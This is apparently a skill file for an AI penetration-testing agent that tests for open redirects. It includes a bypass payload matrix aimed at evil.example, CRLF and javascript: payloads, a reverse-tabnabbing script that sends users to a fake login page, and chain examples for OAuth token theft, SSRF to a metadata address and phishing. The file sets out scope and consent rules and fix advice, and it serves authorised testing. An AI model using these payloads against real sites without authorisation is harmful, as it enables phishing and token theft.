---
id: open-redirect
name: Open Redirect
description: "Open redirect: parameter/sink discovery, filter-bypass matrix (protocol-relative, userinfo, backslash, encoded, parser confusion), tabnabbing, and chain primitives (OAuth token theft, SSRF, CSRF Referer bypass)."
aliases: [open-redirect, url-redirect, redirect]
triggers: [open redirect, redirect parameter, url parameter, tabnabbing, javascript redirect, location header, returnurl, redirect_uri]
route: client
---

# Open Redirect

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Scope is open redirect (the primitive). Chained exploitation → oauth / ssrf / csrf / phishing (never real victims). -->
<!-- Tool watchdog applies: any parameter fuzzer > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: a 30x Location (or JS navigation) to your domain. -->
<!-- No destructive proofs: never redirect a real victim; PoC with your own test account. -->

## When to use

A URL parameter, form action, or JavaScript sink controls the navigation target.

Also use when:

- Parameters like `url`, `redirect`, `next`, `dest`, `return`, `returnUrl`, `continue`, `go`, `to`, `out`, `link`, `ref`, `callback`.
- A 301/302 `Location` header contains user input.
- `window.location`, `window.location.href`, `location.replace`, `window.open`, `document.location` receive user input.
- OAuth `redirect_uri`, logout `next=`, login `return=` flows.
- `<a target="_blank">` without `rel="noopener"` (tabnabbing).

Out of scope (load the listed skill):

- OAuth `redirect_uri` allowlist bypass → `oauth`
- SSRF via server-side redirect following → `ssrf`
- CSRF Referer bypass chain → `csrf`
- Phishing real users → never (report the primitive, not a live campaign)

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A test account you control (never a real victim).
- A domain you control, or the user-provided Collaborator (OOB consent rule).
- Baseline request/response for each candidate parameter (raw, timestamped).
- Stop condition written: first 30x Location (or JS navigation) to your domain, then stop.
- Tool watchdog armed (see below).

## OOB consent rule (mandatory)

If this skill requires a callback domain (to prove the redirect lands on you):

1. **Ask the user first**, before sending any payload.
2. Options: **Burp Collaborator**, **Interactsh**, **user's own domain** (preferred).
3. Record the approved domain in `notes/session-bootstrap.md`.
4. Never self-trigger the domain.
5. Never use a public/shared collaborator without approval.

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to `ffuf`/`gf`/`qsreplace` redirect fuzzers, crawlers, parameter discovery.

## Phase 0 — Find the redirect sinks

### Parameter names (high frequency)

```text
url, redirect, next, dest, destination, redir, return, returnUrl,
go, forward, target, out, continue, link, view, to, ref, callback,
path, rurl, redirect_uri, next_url, back, backUrl, jump, jumpUrl
```

### Server-side sinks

- HTTP `301`/`302` `Location` header.
- PHP `header("Location: $input")`.
- Python `redirect(input)`.
- Java `response.sendRedirect(input)`.
- Node `res.redirect(input)`.

### Client-side sinks

- `window.location = input`
- `window.location.href = input`
- `window.location.replace(input)`
- `window.open(input)`
- `document.location = input`

### Discovery workflow

- [ ] Crawl as each role (including unauthenticated).
- [ ] Grep JS bundles for the sink keywords.
- [ ] Capture traffic around login/logout/return flows.
- [ ] `gf redirect` on URL lists (bounded).
- [ ] Record every candidate parameter + sink type + auth state.

## Phase 1 — Baseline confirmation

Send a benign external URL to the sink and observe:

```bash
curl -s -D - "https://target.com/redirect?url=https://example.org/" -o /dev/null | grep -i '^location:'
```

- [ ] `30x Location: https://example.org/` → server-side redirect.
- [ ] `Location` matches input or contains it → open redirect candidate.
- [ ] JS sink: open the page in a browser; check `window.location` after load.
- [ ] Confirm the redirect actually lands on the external URL (not a block page).
- [ ] Repeat with a second external URL to rule out caching.

## Phase 2 — Filter-bypass matrix

Test one variant at a time. Log status + `Location` for each.

| Validation | Bypass payload |
| --- | --- |
| Starts with `/` | `//evil.example` (protocol-relative) |
| Blocks `http://` | `//evil.example`, `https://evil.example`, `\/\/evil.example` |
| Starts with `https://trusted.com` | `https://trusted.com@evil.example` (userinfo) |
| Domain contains `trusted.com` | `evil.example?trusted.com`, `trusted.com.evil.example` |
| `endswith('trusted.com')` | `https://evil.example/www.trusted.com` |
| Relative-only regex `^/[^/]` | `/\evil.example`, `/\/evil.example` |
| Allowlist by suffix | subdomain takeover on `*.trusted.com` |
| Exact prefix match | `https://trusted.com.evil.example`, `https://trusted.com@evil.example` |

### Protocol-relative

```text
//evil.example
```

### Userinfo

```text
https://trusted.com@evil.example
https://evil.example#@trusted.com
https://evil.example?trusted.com
```

### Backslash confusion

```text
/\evil.example
/\/evil.example
\/\/evil.example
```

Browsers normalize `\` to `/`.

### URL encoding / double encoding

```text
https://trusted.com/%2F%2Fevil.example
//evil%252eexample
```

### Parser confusion

```text
http://evil.example#@trusted.com
http://evil.example?trusted.com
http://trusted.com%00@evil.example
//evil.example\@trusted.com
//trusted.com@evil.example
https://attacker%E3%80%82target.com   (U+3002 fullwidth dot)
https://attacker．com                  (U+FF0E fullwidth dot)
```

### CRLF / header injection

```text
/%0d%0aLocation:%20https://evil.example
```

Only if the server reflects the path in a header context.

### Tab/newline in scheme

```text
java%09script:alert(1)
```

### JavaScript sink

```text
javascript:alert(document.domain)
data:text/html,<script>location='https://evil.example'</script>
```

- [ ] `javascript:` only fires on client-side sinks (not server `Location`).
- [ ] Record which variant produced a 30x to your domain.

## Phase 3 — Tabnabbing (reverse tabnabbing)

### Detection

```html
<!-- Vulnerable -->
<a href="https://external.example" target="_blank">Click</a>
<!-- Safe -->
<a href="https://external.example" target="_blank" rel="noopener noreferrer">Click</a>
```

### Exploitation (PoC on your own page)

```js
if (window.opener) {
  window.opener.location = "https://evil.example/fake-login.html";
}
```

- [ ] Look at user-generated content with links (forums, comments, profiles).
- [ ] Look at `target="_blank"` links to external domains.
- [ ] PDF viewers / document previews opening in new tabs.
- [ ] PoC only on your own test page; do not redirect a real victim.

## Phase 4 — Chain primitives (reference only)

Chained exploitation lives in the specialist skills. This phase lists the
primitives so you know when to hand off.

### OAuth token theft

```text
/authorize?response_type=token
  &client_id=CLIENT
  &redirect_uri=https://target.com/callback/../redirect?url=https://evil.example
  &scope=read
```

- [ ] Full chains (implicit/code/id_token) live in `oauth` (Phase 8).
- [ ] This skill proves the open redirect; `oauth` proves the token capture.

### SSRF via server-side redirect

```text
?url=https://attacker.example/redirect-to-internal
# attacker.example returns 302 -> http://169.254.169.254/
```

- [ ] Full chains (multi-hop, DNS rebinding, protocol escalation) live in `ssrf`.
- [ ] This skill proves the redirect; `ssrf` proves internal reachability.

### CSRF Referer bypass

```text
1. Attacker page links to: https://trusted.com/redirect?url=https://trusted.com/change-email
2. Redirect preserves Referer = trusted.com
3. CSRF protection passes
```

- [ ] Full chain lives in `csrf`.
- [ ] This skill proves the redirect; `csrf` proves the state change.

### Phishing amplification

```text
https://bigbank.com/redirect?url=https://bigbank-login.evil.example
```

- [ ] Report the primitive; never run a live phishing campaign.

## High-value signals

- 30x `Location` to your domain (server-side).
- JS navigation to your domain (client-side).
- Redirect fires after login/logout/return (auth-context redirect).
- Redirect preserves query/fragment (chaining primitive).
- Redirect on an OAuth `redirect_uri` allowlisted domain (token theft chain).
- Redirect followed by a server-side fetcher (SSRF chain).
- Tabnabbing on a `target="_blank"` link without `rel="noopener"`.

## Evidence

- Exact request + raw response with the `Location` header (redacted).
- The bypass variant used (encoding, parser trick).
- For JS sinks: browser screenshot with `window.location` + network trace.
- For tabnabbing: the vulnerable HTML + PoC page + screenshot.
- For chain primitives: a note that the chain is proven in `oauth`/`ssrf`/`csrf`.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- `Location` set to a path on the same origin (`/login`).
- Redirect blocked by an intermediate interstitial page.
- External URL accepted but rewritten to a safe domain.
- `javascript:` reflected but CSP blocks execution.
- Protocol-relative blocked by X-Frame-Options or CSP `navigate-to`.
- Client-side sink but no user-controllable source reaches it.
- Redirect only after a successful privileged action (no attacker leverage).
- Tabnabbing on a link the victim must click with a warning (low impact).

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `redirect_confirmed`, `redirect_filter_bypass`,
  `redirect_protocol_relative`, `redirect_userinfo`, `redirect_backslash`,
  `redirect_parser_confusion`, `redirect_js_sink`, `redirect_tabnabbing`,
  `redirect_oauth_chain`, `redirect_ssrf_chain`, `redirect_csrf_chain`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first 30x `Location` (or JS navigation) to your domain.
- No destructive proofs: never redirect a real victim; PoC with your own test account.
- No live phishing campaigns.
- No high-volume parameter fuzzing; bounded, logged.
- Chained exploitation is cross-referenced, not run here.

## Reporting

Describe the parameter, the sink (server `Location` vs JS), the bypass used, and
the boundary reached. Include the raw request, the `Location` header, and the
bypass variant. For tabnabbing, include the vulnerable HTML. If the primitive
chains into OAuth/SSRF/CSRF, state that the chain is proven in the specialist
skill and link the evidence. Recommend: allowlist redirect targets (exact match),
reject protocol-relative and userinfo forms, canonicalize before validation, and
add `rel="noopener noreferrer"` to external links.
